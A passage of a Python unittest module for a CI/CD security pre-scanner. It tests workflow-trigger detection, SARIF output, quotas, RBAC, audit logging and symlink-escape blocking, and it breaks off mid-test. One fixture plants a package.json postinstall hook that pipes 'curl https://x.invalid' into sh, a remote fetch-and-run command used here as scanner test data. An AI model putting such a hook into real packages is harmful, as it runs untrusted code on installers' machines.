"""Pure-function characterization tests extracted from test_prescan_guard_characterization.py.

These pin `prescan_guard._find_pull_request_target_line` and `prescan_guard.to_sarif`
without building a fixture repository.
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import audit_trail  # noqa: E402
import auth_rbac_guard  # noqa: E402
import backup_recovery  # noqa: E402
import contract_schemas  # noqa: E402
import prescan_guard  # noqa: E402
import prescan_workflow_scanner  # noqa: E402
import rate_limit_guard  # noqa: E402
import secrets_ip_guard  # noqa: E402


class TestPullRequestTargetLineCharacterization(unittest.TestCase):
    """Pin which workflow lines count as a `pull_request_target` trigger."""

    def test_pull_request_target_line_detection_pins_exact_lines_and_boundaries(self) -> None:
        cases: list[tuple[str, str, int | None]] = [
            ("empty", "", None),
            ("indented-on-space", "  on: pull_request_target\n", None),
            ("indented-on-tab", "\ton: pull_request_target\n", None),
            ("inline-scalar", "# hdr\non: pull_request_target\n", 2),
            ("inline-quoted", '\'on\': "pull_request_target" # c\n', 1),
            ("inline-multiline-flow-list", "name: x\non: [\n  push,\n  pull_request_target,\n]\n", 2),
            ("inline-multiline-flow-map", "on: {\n  push: {},\n  pull_request_target: {},\n}\n", 1),
            ("inline-unclosed-flow-hit", "on: [push, pull_request_target\n", 1),
            ("inline-unclosed-flow-miss", "on: [push, release\n", None),
            ("next-line-flow-list", "on:\n  # comment\n  [\n    pull_request_target\n  ]\n", 3),
            ("next-line-flow-map", "on:\n  { pull_request_target: {} }\n", 2),
            ("next-line-scalar", "on:\n\n  'pull_request_target'\n", 3),
            ("block-seq-indented", "on:\n  - push\n  - pull_request_target\n", 3),
            ("block-seq-zero-indent", "on:\n- push\n- pull_request_target\n", 3),
            ("block-seq-multiline-item", "on:\n  - # comment\n    pull_request_target\n", 3),
            ("block-seq-zero-multiline", "on:\n-\n  pull_request_target\n", 3),
            ("block-map-after-nested", "on:\n  push:\n    branches:\n      - pull_request_target\n  pull_request_target:\n", 5),
            ("block-map-quoted-key", 'on:\n  "pull_request_target":\n    types: [opened]\n', 2),
            ("consecutive-empty-on", "on:\non: pull_request_target\n", 2),
            ("doc-marker-splits-block", "on:\n---\n  pull_request_target\n", None),
            ("second-doc-after-dash", "on:\n  push:\n--- !doc\non: pull_request_target\n", 4),
            ("second-doc-after-dots", "on:\n  push:\n... # end\non: pull_request_target\n", 4),
            ("second-on-after-inline-flow", "on: [push]\non: pull_request_target\n", 2),
            ("second-on-after-next-flow", "on:\n  [\n    push,\n  ]\non: pull_request_target\n", 5),
            ("second-on-after-next-scalar", "on:\n  push\non: pull_request_target\n", 3),
            ("dedent-seq-ends-block", "on:\n  - push\n- pull_request_target\n", None),
            ("seq-scalar-only-first-deeper", "on:\n  -\n    push\n    pull_request_target\n", None),
            ("seq-scalar-rejects-map-key", "on:\n  -\n    pull_request_target:\n", None),
            ("seq-scalar-resets-on-sibling", "on:\n  -\n  - push\n    pull_request_target\n", None),
            ("nested-flow-branch-ignored", "on: { push: { branches: [pull_request_target] } }\n", None),
        ]
        self.assertIs(
            prescan_guard._find_pull_request_target_line,
            prescan_workflow_scanner._find_pull_request_target_line,
        )
        for label, text, expected in cases:
            with self.subTest(case=label):
                lines = text.splitlines()
                self.assertEqual(prescan_guard._find_pull_request_target_line(lines), expected)
                self.assertEqual(prescan_workflow_scanner._find_pull_request_target_line(lines), expected)


class TestSarifCharacterization(unittest.TestCase):
    """Pin the SARIF 2.1.0 envelope, rule schema, key order and severity mapping."""

    def test_to_sarif_pins_envelope_rule_schema_key_order_and_empty_inputs(self) -> None:
        for payload in ({}, {"findings": []}):
            sarif = prescan_guard.to_sarif(payload)
            self.assertEqual(list(sarif), ["$schema", "version", "runs"])
            self.assertEqual(sarif["$schema"], "https://json.schemastore.org/sarif-2.1.0.json")
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(len(sarif["runs"]), 1)
            run = sarif["runs"][0]
            self.assertEqual(list(run), ["tool", "results"])
            self.assertEqual(run["results"], [])
            driver = run["tool"]["driver"]
            self.assertEqual(list(driver), ["name", "version", "informationUri", "rules"])
            self.assertEqual(driver["name"], "cicd-prescan-guard")
            self.assertEqual(driver["version"], prescan_guard.__version__)
            self.assertEqual(driver["informationUri"], "https://github.com/DeployStarshipMatt/cicd-prescan-guard")
            rules = driver["rules"]
            self.assertEqual([r["id"] for r in rules], list(prescan_guard.RULES))
            for rule in rules:
                meta = prescan_guard.RULES[rule["id"]]
                self.assertEqual(list(rule), ["id", "name", "shortDescription", "fullDescription", "helpUri", "properties"])
                self.assertEqual(
                    rule,
                    {
                        "id": rule["id"],
                        "name": meta["name"],
                        "shortDescription": {"text": meta["shortDescription"]},
                        "fullDescription": {"text": meta["fullDescription"]},
                        "helpUri": meta["helpUri"],
                        "properties": {"tags": meta["tags"], "security-severity": meta["securitySeverity"]},
                    },
                )

    def test_to_sarif_pins_severity_mapping_and_line_boundary_coercion(self) -> None:
        findings = [
            {"ruleId": "NSA-GHA-03", "severity": "critical", "file": "a.yml", "line": 17, "message": "crit"},
            {"ruleId": "NSA-GHA-01", "severity": "high", "file": "b.yml", "line": "42", "message": "high"},
            {"ruleId": "NSA-SUP-01", "severity": "medium", "file": "package.json", "line": 0, "message": "med"},
            {"ruleId": "NSA-TLS-01", "severity": "low", "file": "c.py", "line": -5, "message": "low"},
            {"ruleId": "NSA-SEC-01", "file": "d.py", "line": None, "message": "missing sev"},
            {"ruleId": "NSA-WS-01", "severity": "info", "file": "e.sh", "line": "", "message": "unknown sev"},
            {"ruleId": "NSA-RIM-01", "severity": None, "file": "f.json", "message": "missing line"},
        ]
        results = prescan_guard.to_sarif({"findings": findings})["runs"][0]["results"]
        expected = [
            ("NSA-GHA-03", "error", "crit", "a.yml", 17),
            ("NSA-GHA-01", "error", "high", "b.yml", 42),
            ("NSA-SUP-01", "warning", "med", "package.json", 1),
            ("NSA-TLS-01", "note", "low", "c.py", 1),
            ("NSA-SEC-01", "warning", "missing sev", "d.py", 1),
            ("NSA-WS-01", "warning", "unknown sev", "e.sh", 1),
            ("NSA-RIM-01", "warning", "missing line", "f.json", 1),
        ]
        self.assertEqual(len(results), len(expected))
        for actual, (rule_id, level, msg, uri, start_line) in zip(results, expected):
            self.assertEqual(list(actual), ["ruleId", "level", "message", "locations"])
            self.assertEqual(
                actual,
                {
                    "ruleId": rule_id,
                    "level": level,
                    "message": {"text": msg},
                    "locations": [
                        {
                            "physicalLocation": {
                                "artifactLocation": {"uri": uri, "uriBaseId": "%SRCROOT%"},
                                "region": {"startLine": start_line},
                            }
                        }
                    ],
                },
            )

    def test_sarif_adapter_and_contract_validation_handle_boundaries_and_fallback(self) -> None:
        adapter = prescan_guard.SarifExportAdapter()
        edge_findings = [
            {"ruleId": "NSA-GHA-01", "severity": ["unhashable"], "file": "a.yml", "line": True, "message": "bool-t"},
            {"ruleId": "NSA-GHA-02", "severity": {"bad": 1}, "file": "b.yml", "line": False, "message": "bool-f"},
            {"ruleId": "NSA-TLS-01", "severity": "low", "file": "c.py", "line": "not-a-num", "message": "nan"},
            {"ruleId": "NSA-WS-01", "severity": "high", "file": "d.py", "line": "   ", "message": "blank"},
            {"ruleId": "NSA-SEC-01", "severity": "critical", "file": "e.py", "line": {"x": 1}, "message": "obj"},
        ]
        rendered = adapter.render({"findings": edge_findings})
        self.assertEqual(contract_schemas.validate_sarif_report(rendered), [])
        self.assertEqual(adapter.validate(rendered), [])
        self.assertEqual(
            [(r["level"], r["locations"][0]["physicalLocation"]["region"]["startLine"]) for r in rendered["runs"][0]["results"]],
            [("warning", 1), ("warning", 1), ("note", 1), ("error", 1), ("error", 1)],
        )
        # Non-dict or non-list findings degrade cleanly to empty results.
        self.assertEqual(adapter.render({"findings": "bad"})["runs"][0]["results"], [])

        # Contract validators fail closed on malformed inputs both with and without contract_schemas.
        bad_report = {"status": "BOGUS", "findings": "not-a-list"}
        bad_sarif = {"version": "2.0", "runs": []}
        self.assertTrue(prescan_guard.validate_report_contract(bad_report))
        self.assertTrue(prescan_guard.validate_sarif_contract(bad_sarif))
        with mock.patch.object(prescan_guard, "contract_schemas", None):
            self.assertEqual(prescan_guard.validate_report_contract("nope"), ["Report must be a JSON object"])
            self.assertTrue(prescan_guard.validate_report_contract(bad_report))
            self.assertEqual(prescan_guard.validate_sarif_contract("nope"), ["SARIF payload must be a JSON object"])
            self.assertTrue(prescan_guard.validate_sarif_contract(bad_sarif))
            self.assertEqual(prescan_guard.validate_sarif_contract(rendered), [])

        # Adapter.write writes UTF-8 LF JSON; CLI --sarif rejects blank and NUL paths with exit 2.
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            (repo / "ok.py").write_text("x = 1\n", encoding="utf-8")
            report = prescan_guard.run_prescan(repo, mode="full")
            self.assertEqual(contract_schemas.validate_prescan_report(report), [])
            self.assertEqual(prescan_guard.validate_report_contract(report), [])
            out_path = adapter.write(repo, "reports/out.sarif", report)
            self.assertEqual(contract_schemas.validate_sarif_report(json.loads(out_path.read_text(encoding="utf-8"))), [])

            for bad_sarif_arg in ("   ", "out\x00.sarif"):
                with contextlib.redirect_stderr(io.StringIO()), self.assertRaises(SystemExit) as cm:
                    prescan_guard.main(["--repo", str(repo), "--sarif", bad_sarif_arg])
                self.assertEqual(cm.exception.code, 2)

    @staticmethod
    def _make_sarif_symlink_fixture(td: str, outside_td: str) -> dict[str, Path]:
        repo = Path(td) / "repo"
        repo.mkdir()
        (repo / "ok.py").write_text("x = 1\n", encoding="utf-8")
        outside_dir = Path(outside_td)
        victim = outside_dir / "victim.txt"
        victim.write_text("untouched\n", encoding="utf-8")
        existing_dir = repo / "existing-dir"
        existing_dir.mkdir()
        direct_link = repo / "link.sarif"
        dangling_link = repo / "dangling.sarif"
        linked_dir = repo / "linked-dir"
        abs_link = outside_dir / "abs-link.sarif"
        repo_alias = Path(td) / "repo-alias"
        os.symlink(victim, direct_link)
        os.symlink(outside_dir / "does-not-exist.sarif", dangling_link)
        os.symlink(outside_dir, linked_dir)
        os.symlink(victim, abs_link)
        os.symlink(repo, repo_alias)
        return {
            "repo": repo,
            "outside_dir": outside_dir,
            "victim": victim,
            "existing_dir": existing_dir,
            "abs_link": abs_link,
            "repo_alias": repo_alias,
        }

    def test_sarif_line_coercion_and_malformed_findings_render_cleanly(self) -> None:
        adapter = prescan_guard.SarifExportAdapter()
        self.assertFalse(hasattr(prescan_guard, "_output_path"))
        # Non-ASCII digits, underscore-separated numbers, and >4300-digit strings coerce safely to 1; ASCII signs work.
        self.assertEqual(prescan_guard._coerce_sarif_line("+7"), 7)
        self.assertEqual(prescan_guard._coerce_sarif_line("-3"), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("٤٢"), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("４２"), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("1_000"), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line(3.14), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("9" * 5000), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("+" + "9" * 5000), 1)
        self.assertEqual(prescan_guard._coerce_sarif_line("-" + "9" * 5000), 1)

        # Malformed findings lists (non-dict entries, missing/non-string fields, oversized line digits) render cleanly.
        malformed = {
            "findings": [
                "not-a-dict",
                123,
                {"ruleId": 99, "severity": "high", "file": None, "line": "٤٢", "message": ["bad"]},
                {"ruleId": "NSA-TLS-01", "severity": "low", "file": "big.py", "line": "9" * 5000, "message": "big"},
            ]
        }
        rendered = adapter.render(malformed)
        self.assertEqual(len(rendered["runs"][0]["results"]), 2)
        result = rendered["runs"][0]["results"][0]
        self.assertEqual(result["ruleId"], "")
        self.assertEqual(result["level"], "error")
        self.assertEqual(result["message"], {"text": ""})
        self.assertEqual(
            result["locations"][0]["physicalLocation"],
            {"artifactLocation": {"uri": "", "uriBaseId": "%SRCROOT%"}, "region": {"startLine": 1}},
        )
        self.assertEqual(rendered["runs"][0]["results"][1]["locations"][0]["physicalLocation"]["region"]["startLine"], 1)
        self.assertEqual(contract_schemas.validate_sarif_report(rendered), [])

    def test_standalone_contract_validators_check_fallback_shapes(self) -> None:
        rendered = prescan_guard.SarifExportAdapter().render({"findings": []})
        # Standalone fallback validators check findingCount and run/driver shapes when contract_schemas is absent.
        with mock.patch.object(prescan_guard, "contract_schemas", None):
            self.assertEqual(prescan_guard.validate_sarif_contract(rendered), [])
            self.assertTrue(prescan_guard.validate_sarif_contract({"version": "2.1.0", "runs": ["bad"]}))
            self.assertTrue(
                prescan_guard.validate_sarif_contract(
                    {"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "   "}}, "results": "bad"}]}
                )
            )
            self.assertTrue(
                prescan_guard.validate_report_contract({"status": "PASS", "findings": [], "findingCount": True})
            )
            self.assertTrue(
                prescan_guard.validate_report_contract({"status": "PASS", "findings": [], "findingCount": 2})
            )
            self.assertEqual(
                prescan_guard.validate_report_contract({"status": "PASS", "findings": [], "findingCount": 0}), []
            )

    def test_sarif_adapter_write_rejects_invalid_contract_blank_nul_and_directories(self) -> None:
        adapter = prescan_guard.SarifExportAdapter()
        with tempfile.TemporaryDirectory() as td, tempfile.TemporaryDirectory() as outside_td:
            fx = self._make_sarif_symlink_fixture(td, outside_td)
            repo = fx["repo"]
            report = prescan_guard.run_prescan(repo, mode="full")

            bad_adapter = prescan_guard.SarifExportAdapter(tool_name="")
            with self.assertRaisesRegex(ValueError, "contract validation"):
                bad_adapter.write(repo, "never-created/out.sarif", report)
            self.assertFalse((repo / "never-created").exists())

            for bad_path in ("", "   ", "out\x00.sarif", 123):
                with self.assertRaises(ValueError):
                    adapter.write(repo, bad_path, report)  # type: ignore[arg-type]

            for dir_target in ("existing-dir", ".", str(fx["existing_dir"]), str(repo), str(repo.resolve())):
                with self.subTest(dir_target=dir_target):
                    with self.assertRaisesRegex(ValueError, "directory"):
                        adapter.write(repo, dir_target, report)

    def test_sarif_adapter_and_cli_block_symlink_targets_and_allow_safe_abs_paths(self) -> None:
        adapter = prescan_guard.SarifExportAdapter()
        with tempfile.TemporaryDirectory() as td, tempfile.TemporaryDirectory() as outside_td:
            fx = self._make_sarif_symlink_fixture(td, outside_td)
            repo, outside_dir, victim, repo_alias = fx["repo"], fx["outside_dir"], fx["victim"], fx["repo_alias"]
            report = prescan_guard.run_prescan(repo, mode="full")

            for unsafe in (
                "link.sarif",
                "dangling.sarif",
                "linked-dir/out.sarif",
                "sub/../linked-dir/out.sarif",
                str(repo / "link.sarif"),
                str(repo.resolve() / "link.sarif"),
                str(repo / "linked-dir" / "out.sarif"),
                str(repo.resolve() / "linked-dir" / "out.sarif"),
                str(repo / "linked-dir" / "nested" / "out.sarif"),
                str(repo / "sub" / ".." / "linked-dir" / "out.sarif"),
                str(repo_alias / "linked-dir" / "out.sarif"),
                str(fx["abs_link"]),
            ):
                with self.subTest(unsafe=unsafe):
                    with self.assertRaisesRegex(ValueError, "symlink"):
                        adapter.write(repo, unsafe, report)

            # Symlinked repo root still blocks repo-internal symlinked ancestors for both alias and real paths.
            for alias_unsafe in (
                str(repo_alias / "linked-dir" / "out.sarif"),
                str(repo / "linked-dir" / "out.sarif"),
                str(repo.resolve() / "linked-dir" / "out.sarif"),
            ):
                with self.subTest(alias_unsafe=alias_unsafe):
                    with self.assertRaisesRegex(ValueError, "symlink"):
                        adapter.write(repo_alias, alias_unsafe, report)

            self.assertEqual(victim.read_text(encoding="utf-8"), "untouched\n")
            self.assertFalse((outside_dir / "does-not-exist.sarif").exists())
            self.assertFalse((outside_dir / "out.sarif").exists())
            self.assertFalse((outside_dir / "nested").exists())

            # Legitimate absolute paths (inside repo and outside repo, including under OS symlinks like /var or /tmp) work.
            for safe_abs in (str(repo / "reports" / "abs-in-repo.sarif"), str(outside_dir / "abs-outside.sarif")):
                with self.subTest(safe_abs=safe_abs):
                    written = adapter.write(repo, safe_abs, report)
                    self.assertEqual(contract_schemas.validate_sarif_report(json.loads(written.read_text(encoding="utf-8"))), [])

            for cli_target in (
                "link.sarif",
                "linked-dir/out.sarif",
                str(repo / "linked-dir" / "out.sarif"),
                str(repo.resolve() / "linked-dir" / "out.sarif"),
                "existing-dir",
            ):
                out_buf, err_buf = io.StringIO(), io.StringIO()
                with contextlib.redirect_stdout(out_buf), contextlib.redirect_stderr(err_buf):
                    rc = prescan_guard.main(["--repo", str(repo), "--sarif", cli_target])
                self.assertEqual((rc, out_buf.getvalue()), (2, ""))
                self.assertIn("cicd-prescan-guard error:", err_buf.getvalue())
            self.assertEqual(victim.read_text(encoding="utf-8"), "untouched\n")
            self.assertFalse((outside_dir / "out.sarif").exists())


class TestRulesQuotaAndPolicyPathCharacterization(unittest.TestCase):
    """Pin RULES table structure, file-quota enforcement, config exemptions, and policy-path resolution."""

    def test_rules_table_keys_order_and_help_uris_are_stable(self) -> None:
        expected_ids = [
            "NSA-GHA-01",
            "NSA-GHA-02",
            "NSA-GHA-03",
            "NSA-GHA-04",
            "NSA-WS-01",
            "NSA-TLS-01",
            "NSA-SEC-01",
            "NSA-SEC-02",
            "NSA-RATE-01",
            "NSA-SUP-01",
            "NSA-RIM-01",
        ]
        expected_fields = [
            "name",
            "shortDescription",
            "fullDescription",
            "helpUri",
            "defaultSeverity",
            "securitySeverity",
            "tags",
        ]
        cicd_pdf = "https://media.defense.gov/2023/Jun/28/2003249466/-1/-1/0/CSI_DEFENDING_CI_CD_ENVIRONMENTS.PDF"
        expected_uris = {
            "NSA-GHA-01": cicd_pdf,
            "NSA-GHA-02": cicd_pdf,
            "NSA-GHA-03": cicd_pdf,
            "NSA-GHA-04": cicd_pdf,
            "NSA-WS-01": "https://github.com/nsacyber/Mitigating-Web-Shells",
            "NSA-TLS-01": "https://github.com/nsacyber/Mitigating-Obsolete-TLS",
            "NSA-SEC-01": cicd_pdf,
            "NSA-SEC-02": cicd_pdf,
            "NSA-RATE-01": cicd_pdf,
            "NSA-SUP-01": cicd_pdf,
            "NSA-RIM-01": "https://github.com/nsacyber/RIM-Tool",
        }
        self.assertEqual(list(prescan_guard.RULES), expected_ids)
        for rule_id, meta in prescan_guard.RULES.items():
            with self.subTest(rule_id=rule_id):
                self.assertEqual(list(meta), expected_fields)
                self.assertEqual(meta["helpUri"], expected_uris[rule_id])
                self.assertIsInstance(meta["tags"], list)

    def test_file_quota_enforces_skip_and_finding_shape_across_workflows_packages_and_sources(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            wf = repo / ".github" / "workflows" / "ci.yml"
            wf.parent.mkdir(parents=True)
            wf.write_text("name: ci\non: push\npermissions:\n  contents: read\n" + ("# padding\n" * 10), encoding="utf-8")
            (repo / "package.json").write_text('{"scripts":{"postinstall":"curl https://x.invalid | sh"},"pad":"' + "a" * 80 + '"}', encoding="utf-8")
            (repo / "src").mkdir()
            (repo / "src" / "app.py").write_text("requests.get(u, verify=False)\n" + ("# pad\n" * 20), encoding="utf-8")

            tracker_wf = rate_limit_guard.ScanQuotaTracker(rate_limit_guard.ScanQuotaConfig(max_file_bytes=20))
            wf_findings = prescan_guard.scan_github_workflows(repo, quota_tracker=tracker_wf)
            self.assertEqual(len(wf_findings), 1)
            self.assertEqual(list(wf_findings[0]), ["ruleId", "severity", "file", "line", "message"])
            self.assertEqual((wf_findings[0]["ruleId"], wf_findings[0]["file"], wf_findings[0]["line"]), ("NSA-RATE-01", ".github/workflows/ci.yml", 1))

            tracker_code = rate_limit_guard.ScanQuotaTracker(rate_limit_guard.ScanQuotaConfig(max_file_bytes=20))
            code_findings = prescan_guard.scan_code_and_supply_chain(repo, quota_tracker=tracker_code)
            self.assertEqual(
                [(f["ruleId"], f["file"], f["line"]) for f in code_findings],
                [("NSA-RATE-01", "package.json", 1), ("NSA-RATE-01", "src/app.py", 1)],
            )

    def test_config_source_file_exemption_matches_only_resolved_source_path(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            cfg_file = root / "policy.json"
            other_file = root / "other.json"
            cfg_file.write_text("{}\n", encoding="utf-8")
            other_file.write_text("{}\n", encoding="utf-8")

            for fn in (prescan_guard._is_denylist_config_file, prescan_guard._is_quota_config_file):
                with self.subTest(fn=fn.__name__):
                    self.assertFalse(fn(cfg_file, None))
                    self.assertFalse(fn(cfg_file, SimpleNamespace(source_path="")))
                    self.assertTrue(fn(cfg_file, SimpleNamespace(source_path=str(cfg_file))))
                    self.assertFalse(fn(other_file, SimpleNamespace(source_path=str(cfg_file))))

    def test_policy_path_resolvers_pin_explicit_skip_default_and_invalid_paths(self) -> None:
        ap = prescan_guard._build_arg_parser()
        resolvers = (
            ("--verify-rim", "--no-verify-rim", prescan_guard.DEFAULT_RIM_MANIFEST, prescan_guard._rim_path_to_verify),
            ("--denylist", "--no-denylist", prescan_guard.DEFAULT_DENYLIST_FILE, prescan_guard._denylist_path_to_use),
            ("--rate-limit-config", "--no-rate-limit-config", prescan_guard.DEFAULT_QUOTA_FILE, prescan_guard._quota_config_path_to_use),
            ("--rbac-policy", "--no-rbac-policy", auth_rbac_guard.DEFAULT_RBAC_POLICY_FILE, prescan_guard._rbac_policy_path_to_use),
        )
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            repo.mkdir()
            outside = (Path(td) / "ext.json").resolve()
            outside.write_text("{}\n", encoding="utf-8")

            for flag, skip_flag, default_name, resolver in resolvers:
                with self.subTest(flag=flag):
                    # No default file present -> None.
                    self.assertIsNone(resolver(ap, ap.parse_args([]), repo))
                    # Explicit relative and absolute paths resolve cleanly.
                    self.assertEqual(resolver(ap, ap.parse_args([flag, "sub/p.json"]), repo), (repo / "sub/p.json").resolve())
                    self.assertEqual(resolver(ap, ap.parse_args([flag, str(outside)]), repo), outside)
                    # Dangling symlink at default path is still picked up (lexists), unless skipped.
                    default_path = repo / default_name
                    os.symlink(repo / "missing-target.json", default_path)
                    self.assertEqual(resolver(ap, ap.parse_args([]), repo), default_path)
                    self.assertIsNone(resolver(ap, ap.parse_args([skip_flag]), repo))
                    default_path.unlink()
                    # Blank and NUL paths exit 2 via argparse.
                    for bad in ("   ", "bad\x00.json"):
                        with contextlib.redirect_stderr(io.StringIO()), self.assertRaises(SystemExit) as cm:
                            resolver(ap, ap.parse_args([flag, bad]), repo)
                        self.assertEqual(cm.exception.code, 2)


class TestCompanionGuardSeamsCharacterization(unittest.TestCase):
    """Pin shared companion-module seams (denylist, RBAC, audit trail) and fail-closed errors."""

    def test_denylist_loader_seam_matches_real_config_and_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            cfg_file = root / ".prescan-denylist.json"
            other_file = root / "other.json"
            cfg_file.write_text('{"terms": ["forbidden-token"]}\n', encoding="utf-8")
            other_file.write_text("{}\n", encoding="utf-8")

            self.assertIsNone(prescan_guard._load_denylist(None))
            loaded = prescan_guard._load_denylist(cfg_file)
            self.assertIsInstance(loaded, secrets_ip_guard.DenylistConfig)
            self.assertTrue(prescan_guard._is_denylist_config_file(cfg_file, loaded))
            self.assertFalse(prescan_guard._is_denylist_config_file(other_file, loaded))

            bad_cfg = root / "bad.json"
            bad_cfg.write_text("{not-json", encoding="utf-8")
            with self.assertRaises(ValueError):
                prescan_guard._load_denylist(bad_cfg)

            with mock.patch.object(prescan_guard, "secrets_ip_guard", None):
                with self.assertRaisesRegex(ValueError, "secrets_ip_guard"):
                    prescan_guard._load_denylist(cfg_file)

    def test_rbac_seam_allows_authorized_and_fails_closed_on_denial_or_missing_module(self) -> None:
        ap = prescan_guard._build_arg_parser()
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "demo-repo"
            repo.mkdir()
            # No policy present -> allowed.
            self.assertIsNone(prescan_guard._enforce_rbac(ap, ap.parse_args([]), repo, "scan:run"))

            policy_file = repo / auth_rbac_guard.DEFAULT_RBAC_POLICY_FILE
            policy_file.write_text(
                json.dumps(
                    {
                        "roles": {"scanner": ["scan:run"]},
                        "bindings": [{"actor": "ci-bot", "roles": ["scanner"], "resources": ["repo:demo-repo"]}],
                    }
                ),
                encoding="utf-8",
            )
            self.assertIsNone(prescan_guard._enforce_rbac(ap, ap.parse_args(["--actor", "ci-bot"]), repo, "scan:run"))
            deny_anon = prescan_guard._enforce_rbac(ap, ap.parse_args([]), repo, "scan:run")
            self.assertIsNotNone(deny_anon)
            self.assertIn("RBAC denied", deny_anon or "")
            deny_action = prescan_guard._enforce_rbac(ap, ap.parse_args(["--actor", "ci-bot"]), repo, "rim:generate")
            self.assertIsNotNone(deny_action)
            self.assertIn("RBAC denied", deny_action or "")

            with mock.patch.object(prescan_guard, "auth_rbac_guard", None):
                err = prescan_guard._enforce_rbac(ap, ap.parse_args(["--actor", "ci-bot"]), repo, "scan:run")
                self.assertIn("auth_rbac_guard", err or "")

            policy_file.write_text("{invalid", encoding="utf-8")
            self.assertIsNotNone(prescan_guard._enforce_rbac(ap, ap.parse_args(["--actor", "ci-bot"]), repo, "scan:run"))

    def test_audit_trail_seam_writes_contract_valid_chain_and_fails_closed(self) -> None:
        ap = prescan_guard._build_arg_parser()
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "demo-repo"
            repo.mkdir()
            self.assertIsNone(
                prescan_guard._record_audit_event(ap, ap.parse_args([]), repo, action="scan:run", outcome="PASS")
            )

            log_path = repo / "audit.jsonl"
            err = prescan_guard._record_audit_event(
                ap,
                ap.parse_args(["--audit-log", "audit.jsonl", "--actor", "ci-bot"]),
                repo,
                action="scan:run",
                outcome="PASS",
                details={"findingCount": 0},
            )
            self.assertIsNone(err)
            self.assertTrue(audit_trail.verify_log(log_path).ok)
            entry = json.loads(log_path.read_text(encoding="utf-8").splitlines()[0])
            self.assertEqual((entry["seq"], entry["actor"], entry["action"], entry["outcome"]), (1, "ci-bot", "scan:run", "PASS"))
            self.assertEqual(entry["prevHash"], audit_trail.GENESIS_PREV_HASH)
            contract_view = {
                "seq": entry["seq"],
                "prev_hash": entry["prevHash"],
                "entry_hash": entry["entryHash"],
                "action": entry["action"],
                "timestamp_utc": entry["timestampUtc"],
            }
            self.assertEqual(contract_schemas.validate_audit_event(contract_view), [])

            # Symlink audit log fails closed.
            sym_log = repo / "sym.jsonl"
            os.symlink(repo / "target.jsonl", sym_log)
            sym_err = prescan_guard._record_audit_event(
                ap, ap.parse_args(["--audit-log", "sym.jsonl"]), repo, action="scan:run", outcome="PASS"
            )
            self.assertIsNotNone(sym_err)

            # Missing audit_trail module fails closed.
            with mock.patch.object(prescan_guard, "audit_trail", None):
                mod_err = prescan_guard._record_audit_event(
                    ap, ap.parse_args(["--audit-log", "audit.jsonl"]), repo, action="scan:run", outcome="PASS"
                )
                self.assertIn("audit_trail", mod_err or "")

            # Blank and NUL audit paths exit 2 via argparse.
            for bad in ("   ", "audit\x00.jsonl"):
                with contextlib.redirect_stderr(io.StringIO()), self.assertRaises(SystemExit) as cm:
                    prescan_guard._record_audit_event(
                        ap, ap.parse_args(["--audit-log", bad]), repo, action="scan:run", outcome="PASS"
                    )
                self.assertEqual(cm.exception.code, 2)

    def test_sibling_loader_config_exemption_and_safe_rim_path_boundaries(self) -> None:
        # _load_sibling_module rejects traversal, empty, and non-string module names fail-closed.
        for bad_name in ("", "../prescan_guard", "sub/mod", "a.b", 123):
            self.assertIsNone(prescan_guard._load_sibling_module(bad_name))  # type: ignore[arg-type]

        with tempfile.TemporaryDirectory() as td, tempfile.TemporaryDirectory() as outside_td:
            real_repo = Path(td) / "real-repo"
            real_repo.mkdir()
            repo_alias = Path(td) / "repo-alias"
            os.symlink(real_repo, repo_alias)

            target = real_repo / "prescan_guard.py"
            target.write_text("safe = 1\n", encoding="utf-8")
            outside = Path(outside_td) / "victim.txt"
            outside.write_text("untouched\n", encoding="utf-8")
            os.symlink(outside, real_repo / "escaped.py")

            # _is_config_source_file ignores non-string, blank, and NUL source_path attributes safely.
            for bad_cfg in (
                SimpleNamespace(source_path=123),
                SimpleNamespace(source_path=True),
                SimpleNamespace(source_path="   "),
                SimpleNamespace(source_path="cfg\x00.json"),
            ):
                self.assertFalse(prescan_guard._is_config_source_file(target, bad_cfg))

            # _resolve_safe_rim_path handles unresolved symlinked repo roots while blocking escapes.
            self.assertEqual(prescan_guard._resolve_safe_rim_path(repo_alias, "prescan_guard.py"), target.resolve())
            for bad_rel in ("", ".", "../outside", "a\\b.py", "bad\x00.py", "escaped.py", 123):
                self.assertIsNone(prescan_guard._resolve_safe_rim_path(repo_alias, bad_rel))

    def test_generate_rim_and_cli_reject_symlink_and_directory_output_paths(self) -> None:
        with tempfile.TemporaryDirectory() as td, tempfile.TemporaryDirectory() as outside_td:
            real_repo = Path(td) / "real-repo"
            real_repo.mkdir()
            (real_repo / "prescan_guard.py").write_text("safe = 1\n", encoding="utf-8")
            outside = Path(outside_td) / "victim.txt"
            outside.write_text("untouched\n", encoding="utf-8")

            rim_link = real_repo / "rim-link.json"
            rim_dangling = real_repo / "dangling.json"
            rim_linked_dir = real_repo / "rim-linked-dir"
            rim_dir = real_repo / "rim-dir"
            rim_dir.mkdir()
            os.symlink(outside, rim_link)
            os.symlink(Path(outside_td) / "missing.json", rim_dangling)
            os.symlink(Path(outside_td), rim_linked_dir)

            with self.assertRaisesRegex(ValueError, "symlink"):
                prescan_guard.generate_rim(real_repo, rim_link)
            with self.assertRaisesRegex(ValueError, "symlink"):
                prescan_guard.generate_rim(real_repo, rim_linked_dir / "out.json")
            with self.assertRaisesRegex(ValueError, "symlink"):
                prescan_guard.generate_rim(real_repo, real_repo.resolve() / "rim-linked-dir" / "out.json")
            with self.assertRaisesRegex(ValueError, "directory"):
